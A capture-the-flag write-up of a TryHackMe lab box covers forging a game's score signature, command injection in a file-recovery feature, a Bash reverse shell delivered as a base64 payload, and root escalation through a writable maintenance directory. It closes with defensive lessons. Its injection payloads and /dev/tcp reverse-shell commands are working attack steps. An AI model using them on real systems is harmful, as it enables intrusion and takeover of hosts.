Written By Aryan Giri

# SQ1: The Unwinnable Game - TryHackMe Sidequest 2026

**Platform:** TryHackMe  
**Category:** Boot 2 Root  
**Difficulty:** Easy  
**Points:** 30  
**Target:** `10.48.190.73`  
**Flags:** 5

## Enumeration

Start by scanning the target to identify the exposed services.

```bash
nmap -sC -sV 10.48.190.73
```

<img width="826" height="530" alt="Screenshot 2026-12-06 193504" src="https://github.com/user-attachments/assets/9ceeea4b-ef46-4450-b7a3-831a5cd4c51a" />


The scan reveals two relevant open ports:

- `22/tcp` - SSH
- `31337/tcp` - HTTP

Open the web service in a browser:

```text
http://10.48.190.73:31337
```

<img width="1007" height="795" alt="Screenshot 2026-12-06 193857" src="https://github.com/user-attachments/assets/7b1c5fdb-1054-4e1c-8c5b-afa1d52ab12f" />
<img width="531" height="241" alt="Screenshot 2026-12-06 193917" src="https://github.com/user-attachments/assets/04168413-cd58-4abd-a37b-bb0aabadce5c" />

The page hosts a game operated by the Yeti. Playing normally does not get us very far, so the next step is to inspect how the game works in the browser.

## 1. Bypassing the game score validation

Open the browser's Developer Tools and inspect the JavaScript loaded by the game. Locate `game.js`.

<img width="491" height="230" alt="Screenshot 2026-12-06 194124" src="https://github.com/user-attachments/assets/568e4ac5-30ff-4443-b752-67ad424d071b" />
<img width="515" height="171" alt="Screenshot 2026-12-06 194154" src="https://github.com/user-attachments/assets/9c19e66e-90bf-41e5-8127-df3a619c3e05" />
<img width="635" height="120" alt="Screenshot 2026-12-06 194215" src="https://github.com/user-attachments/assets/2c97ed04-b0b1-4584-83cc-4b28c61568ec" />


The client-side code exposes the values used to calculate the game's request signature. In particular, it contains a secret key and uses an `hmacSha256Hex` function to generate an HMAC-SHA256 signature for the score.

This is the important logic: the browser has access to the signing key, so a player can inspect the implementation and generate a valid signature for a modified score. A secret embedded in client-side JavaScript cannot be treated as secret.

For example, use the function in the browser console to generate a signature for a score of `999`:

```javascript
console.log(hmacSha256Hex("yeti-loves-round-numbers", "999"));
```

Here, `yeti-loves-round-numbers` is the key found in the client-side code.

<img width="670" height="196" alt="Screenshot 2026-12-06 194323" src="https://github.com/user-attachments/assets/02f8d87c-4b72-4b98-bc9c-d7f4e20bb5a2" />

Next, open Burp Suite and enable interception. Return to the game and select **Play Again**. Let the game submit its request. The intercepted JSON request contains the score and its signature (`sig`).

<img width="730" height="296" alt="Screenshot 2026-12-06 194254" src="https://github.com/user-attachments/assets/de47c954-4937-4b70-8eb3-f6036abd5978" />

Change the score to `999` and replace the `sig` value with the signature generated in the browser console. Forward the modified request.

<img width="700" height="234" alt="Screenshot 2026-12-06 194425" src="https://github.com/user-attachments/assets/6f839440-f1cc-47c3-9d49-070ca78888be" />


The server accepts the modified score, and the game reports a win.

<img width="756" height="153" alt="Screenshot 2026-12-06 194438" src="https://github.com/user-attachments/assets/415ad5f6-c914-471e-8f6b-97ffbbc86cc2" />


The application then redirects to the vault page. The first flag is displayed there.

<img width="1051" height="671" alt="image" src="https://github.com/user-attachments/assets/76ad5702-0b88-4f14-a977-d8a5833a894f" />


**Flag 1:** `THM{...}`

## 2. Command injection in the file recovery feature

The vault page contains a file search/recovery feature. Initial attempts to access files through path traversal did not produce a result.

Testing a single quote produced a more useful error:

```text
Command '/opt/cypher-stream/recover.sh '' returned non-zero exit status 2.
```

<img width="808" height="289" alt="Screenshot 2026-12-06 194541" src="https://github.com/user-attachments/assets/af317d47-d76f-4ef7-b0c4-d0812066d799" />


The error reveals that the application invokes `/opt/cypher-stream/recover.sh` and includes the supplied input in a shell command. This suggests that the input may be reaching a command interpreter without safe argument handling.

A simple test payload is:

```text
; ls -la #
```

<img width="840" height="398" alt="Screenshot 2026-12-06 194643" src="https://github.com/user-attachments/assets/6cd617db-b02d-4691-a24e-32c668a9c5e2" />


The command executes and lists files in the application directory. This confirms command injection in the recovery feature.

## 3. Getting a reverse shell

Start a listener on the attacking machine. Use a port that is available in your lab environment.

```bash
nc -lvnp 4444
```

<img width="546" height="139" alt="Screenshot 2026-12-06 194719" src="https://github.com/user-attachments/assets/9cff9c5b-74f7-4c4e-a2d6-41450d97ae90" />


The following example uses a Bash reverse shell. Replace the IP address and port with the address and port reachable from the target machine.

```bash
bash -i >& /dev/tcp/192.168.142.239/4444 0>&1
```

To make the payload easier to pass through the input field, encode the command with Base64:

```bash
printf '%s' 'bash -i >& /dev/tcp/192.168.142.239/4444 0>&1' | base64 -w 0
```

Submit the encoded command through the injection point using the same command-substitution approach:

```text
; echo BASE64_ENCODED_COMMAND | base64 -d | bash #
```

<img width="695" height="154" alt="Screenshot 2026-12-06 194932" src="https://github.com/user-attachments/assets/b1472fda-6b76-4032-8726-167f3f8989af" />


After submitting the payload, check the listener. A connection should arrive and provide a shell on the target.

<img width="653" height="261" alt="Screenshot 2026-12-06 195026" src="https://github.com/user-attachments/assets/5b8010ed-3320-4287-8d6f-ecb948168e42" />


Move to the user's home directory and read the user flag:

```bash
cd
cat user.txt
```

<img width="391" height="103" alt="image" src="https://github.com/user-attachments/assets/276f9a84-53fc-4bff-ad01-59d7a40774c6" />

**Flag 2:** `THM{...}`

## 4. Discovering the operator account

While enumerating the user's home directory, inspect the shell history file:

```bash
ls -la
cat .bash_history
```

<img width="554" height="383" alt="Screenshot 2026-12-06 200829" src="https://github.com/user-attachments/assets/18db3f61-67a6-43ae-8dec-a5c1006e70b4" />



The history shows earlier commands involving `/opt/cypher-stream`, including the use of `keygen.py` and a switch to the `operator` account.

Navigate to the application directory and list its contents:

```bash
cd /opt/cypher-stream
ls -la
```

The directory contains `keygen.py`, supporting application files, and a flag file. Read the enumeration flag:

```bash
cat flag_enum.txt
```

<img width="645" height="255" alt="image" src="https://github.com/user-attachments/assets/f62245df-5d2f-482e-804d-06f507a72f9d" />


**Flag 3:** `THM{...}`

Now inspect the password-generation script:

```bash
cat keygen.py
```


The script generates the password required for the `operator` account. Run it:

```bash
python3 keygen.py
```

Copy the generated value and switch to the operator account:

```bash
su operator
```

Enter the generated password when prompted. Confirm the account change:

```bash
whoami
```

<img width="616" height="272" alt="Screenshot 2026-12-06 201227" src="https://github.com/user-attachments/assets/1cbef618-3c66-442e-a804-c67ec830e184" />


The account switch succeeds. The earlier permission error when listing `/opt` is expected: the operator account does not have permission to browse that directory.

Move to the operator's home directory and enumerate it:

```bash
cd
ls -la
```

The home directory contains a README, a maintenance directory, and the operator flag. Read the flag:

```bash
cat operator.txt
```

<img width="405" height="235" alt="image" src="https://github.com/user-attachments/assets/b73daa64-9436-4e00-b674-205fa002cef9" />


**Flag 4:** `THM{...}`

## 5. Privilege escalation to root

Read the README to understand the maintenance mechanism:

```bash
cat README
```

<img width="723" height="263" alt="Screenshot 2026-12-06 201430" src="https://github.com/user-attachments/assets/ba2714e9-0ea3-4136-99a2-8796f35854d3" />


The instructions explain that files placed in the `maintenance` directory are executed with root privileges after a short delay. This gives us a route to execute a command as root.

Start a second listener on the attacking machine:

```bash
nc -lvnp 4441
```


From the operator shell, write a script into the maintenance directory that connects back to the listener. Replace the example address and port with your own reachable listener details.

```bash
echo 'bash -i >& /dev/tcp/192.168.142.239/4441 0>&1' > maintenance/shell.sh
```


Wait for the maintenance process to execute the script. The listener should receive a new connection running with root privileges.

<img width="1813" height="874" alt="image" src="https://github.com/user-attachments/assets/d02cdd0a-8445-467e-be40-bed1117fb0f5" />


Confirm the effective user and read the final flag:

```bash
whoami
cd /root
cat root.txt
```

<img width="740" height="175" alt="image" src="https://github.com/user-attachments/assets/895f39e6-da48-44d1-b801-a2bca166593d" />


**Flag 5:** `THM{...}`

The box is complete.

## Key lessons

- **Client-side secrets are not secrets.** A signing key shipped in browser JavaScript can be extracted. Server-side validation must not rely on a key that every client receives.
- **Never trust client-controlled scores or state.** The server should calculate game outcomes itself, or validate them using server-held state and secrets.
- **Shell command construction is dangerous.** Passing untrusted input into a shell command can turn a file-recovery feature into command injection. Prefer APIs that pass arguments as an array, avoid invoking a shell, and strictly validate input.
- **Error messages can expose implementation details.** The recovery error disclosed the script path and gave a useful clue about how the application handled input.
- **Review shell history and accessible application files during post-exploitation enumeration.** They can reveal account names, scripts, paths, and operational workflows.
- **Treat generated credentials and helper scripts as sensitive.** An accessible password-generation script can expose a path to another local account.
- **Audit privileged automation.** A maintenance process that executes files from a directory writable by a less-privileged user creates a direct privilege-escalation path. Root-owned automation should use trusted, non-user-writable paths and restrictive permissions.

## MITRE ATT&CK mapping

These mappings describe the behaviours demonstrated in this lab. Some are approximate technique-level associations; the exact mapping depends on the implementation details of the target.

| Activity | MITRE ATT&CK technique | Why it applies |
|---|---|---|
| Manipulating the web application's game request | **T1565.002 - Transmitted Data Manipulation** | The client-submitted score and signature are modified in transit. |
| Exploiting the recovery feature's shell handling | **T1059.004 - Unix Shell** | The injected input results in shell commands being executed on the Linux host. |
| Receiving an interactive shell | **T1059.004 - Unix Shell** | Bash is used to establish an interactive command session. |
| Switching to the operator account using generated credentials | **T1078 - Valid Accounts** | Access is obtained through a valid local account. |
| Executing a script through privileged maintenance automation | **T1053 - Scheduled Task/Job** *(conditional)* | This is relevant if the maintenance mechanism is implemented as a scheduled task or job. Confirm the mechanism before using a more specific sub-technique. |

## Security observations

The room demonstrates several weaknesses that chain together:

1. The game exposes its signing key to the client, allowing request integrity checks to be reproduced.
2. The recovery feature passes user-controlled input into a shell command, enabling command injection.
3. Local files and shell history disclose useful information about the environment and the operator account.
4. The operator account can write into a location consumed by a root-level maintenance process, creating a privilege-escalation path.

The important point is how these weaknesses combine. The initial web flaw provides command execution, local enumeration reveals a route to another account, and unsafe privileged automation provides the final step to root.
